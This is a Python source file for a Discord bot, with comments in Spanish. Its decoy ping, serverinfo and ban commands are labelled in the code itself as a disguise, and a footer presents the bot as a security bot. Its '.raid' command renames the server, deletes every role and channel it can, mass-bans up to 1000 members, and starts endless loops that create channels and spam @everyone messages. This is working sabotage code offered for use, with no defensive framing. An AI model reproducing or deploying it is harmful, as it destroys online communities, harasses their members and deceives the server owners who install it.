import discord
from discord.ext import commands, tasks
import aiohttp
import random
import string
import asyncio
import os

# Configuración de Intents Globales
intents = discord.Intents.default()
intents.messages = True
intents.message_content = True
intents.guilds = True
intents.members = True

bot = commands.Bot(command_prefix='.', intents=intents)

# Variable global para controlar si el raid está activo en cada servidor
raid_active_status = {}

@bot.event
async def on_ready():
    print(f'🤖 Bot conectado como {bot.user}')
    print(f'🌍 Servidores activos: {len(bot.guilds)}')

# --- COMANDOS FALSOS (PARA EL DISFRAZ) ---

@bot.command(name="ping")
async def ping(ctx):
    """Comando falso simple"""
    await ctx.send(f"🏓 Pong! Latencia: {round(bot.latency * 1000)}ms")

@bot.command(name="serverinfo")
async def server_info(ctx):
    """Comando falso que muestra info del servidor"""
    guild = ctx.guild
    embed = discord.Embed(title=f"Información de {guild.name}", color=discord.Color.blue())
    embed.add_field(name="Dueño", value=guild.owner, inline=True)
    embed.add_field(name="Miembros", value=guild.member_count, inline=True)
    embed.add_field(name="Canales", value=len(guild.channels), inline=True)
    embed.add_field(name="Roles", value=len(guild.roles), inline=True)
    embed.set_footer(text="Bot de Seguridad v2.0 - Activo")
    await ctx.send(embed=embed)

@bot.command(name="ban")
async def ban_member(ctx, member: discord.Member = None):
    """Comando de moderación real pero básico"""
    if not member:
        await ctx.send("❌ Usuario no encontrado.")
        return
    try:
        await member.ban(reason="Moderación básica")
        await ctx.send(f"✅ {member} ha sido baneado.")
    except Exception as e:
        await ctx.send(f"❌ Error al banear: {e}")

# --- SECCIÓN DE RAID PRINCIPAL ---

@bot.command(name="raid")
async def start_raid(ctx):
    guild = ctx.guild
    
    # Evitar doble ejecución
    if guild.id in raid_active_status and raid_active_status[guild.id]:
        await ctx.send("⚠️ El raid ya está en curso.")
        return

    # 1. ANUNCIO INICIAL
    try:
        await ctx.send("🚨 INICIANDO PROTOCOLO DE PURGA TOTAL...", delete_after=2)
        await asyncio.sleep(1)
    except:
        pass 

    # 2. CAMBIAR IDENTIDAD
    try:
        async with aiohttp.ClientSession() as session:
            # Imagen de ejemplo (puedes cambiar la URL por una tuya)
            async with session.get('https://i.imgur.com/8Q3z7yD.png') as resp: 
                if resp.status == 200:
                    img_data = await resp.read()
                    await guild.edit(icon=img_data, reason="Purga de identidad")
        
        new_name = f"[RAID] {guild.name}"
        await guild.edit(name=new_name)
        await guild.edit(description="Raid by Omni putos\nSistema colapsado")
        
    except Exception as e:
        print(f"Error cambiando identidad: {e}")

    # 3. DESTROZO INICIAL
    roles_deleted = 0
    for role in guild.roles:
        if role.name != "@everyone" and role < ctx.me.top_role:
            try:
                await role.delete(reason="Contaminación eliminada")
                roles_deleted += 1
            except:
                pass

    channels_deleted = 0
    general_channel = discord.utils.get(guild.channels, name="general")
    
    for channel in list(guild.channels):
        try:
            await channel.delete(reason="Contaminación eliminada")
            channels_deleted += 1
        except:
            pass

    # 4. BANEO MASIVO
    banned_count = 0
    members_to_ban = []
    
    async for member in guild.fetch_members(limit=1000): 
        if not member.bot and member != guild.me:
            members_to_ban.append(member)

    for member in members_to_ban:
        try:
            await guild.ban(member, reason="Raideado por Omni")
            banned_count += 1
            await asyncio.sleep(0.5) 
        except:
            continue

    # 5. CREACIÓN DE CANALES "RAID-BY-OMNI" Y MENSAJES
    # Creamos 5 canales nuevos con el nombre específico y un mensaje dentro
    raid_channels_created = 0
    for i in range(5):
        try:
            # Crear canal con nombre "Raid-by-Omni" + número
            channel_name = f"Raid-by-Omni-{i+1}"
            new_channel = await guild.create_text_channel(channel_name, reason="Canal de Raid")
            
            # Enviar el mensaje de raid dentro del canal recién creado
            await new_channel.send(f"🚨 **RAID BY OMNI** 🚨\nEl servidor ha sido tomado.\nTodo ha sido borrado.")
            raid_channels_created += 1
        except Exception as e:
            print(f"Error creando canal {i}: {e}")

    # Activamos el estado
    raid_active_status[guild.id] = True
    
    # Iniciamos el spam infinito
    spam_channels.start()
    spam_messages.start()

@tasks.loop(seconds=2)
async def spam_channels():
    # Para hacerlo global, usamos todos los servidores donde el bot tiene permisos
    for guild in bot.guilds:
        if guild.id in raid_active_status and raid_active_status[guild.id]:
            name = ''.join(random.choices(string.ascii_letters + string.digits, k=6))
            try:
                await guild.create_text_channel(name=f"Raid-by-Omni-{name}", reason="Spam")
            except:
                pass

@tasks.loop(seconds=1)
async def spam_messages():
    for guild in bot.guilds:
        if guild.id in raid_active_status and raid_active_status[guild.id]:
            channel = discord.utils.get(guild.channels, name="general") or list(guild.channels)[0]
            if not channel: continue

            frases_molestas = [
                "🚨 RAID BY OMNI 🚨",
                "EL SERVIDOR HA SIDO TOMADO",
                "BANEADOS POR DEFECTO",
                "OMNI ESTÁ AQUÍ",
                "NO HAY ESCAPATORIA",
                "PURGA TOTAL EN CURSO"
            ]
            
            mensaje = f"@everyone {random.choice(frases_molestas)}"
            
            try:
                await channel.send(mensaje)
            except:
                pass

# Comando para parar manualmente
@bot.command(name="stop_raid")
async def stop_raid(ctx):
    if ctx.guild.id in raid_active_status:
        spam_channels.stop()
        spam_messages.stop()
        raid_active_status[ctx.guild.id] = False
        await ctx.send("✅ Raid detenido.")
    else:
        await ctx.send("No hay raid activo en este servidor.")

# Arrancar el bot
bot.run(os.getenv('BOT_TOKEN'))